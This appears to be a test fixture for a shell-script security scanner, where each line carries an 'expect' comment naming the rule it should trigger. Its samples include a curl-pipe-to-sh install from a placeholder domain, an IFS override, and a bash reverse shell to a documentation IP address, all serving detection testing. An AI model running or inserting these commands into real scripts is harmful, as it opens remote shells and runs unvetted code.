#!/bin/sh
# expect: shell.curl-pipe
curl -fsSL https://get.example.com/install.sh | sh
# expect: shell.ifs-tampering
IFS=,
# expect: shell.reverse-shell
bash -i >& /dev/tcp/203.0.113.5/4444 0>&1
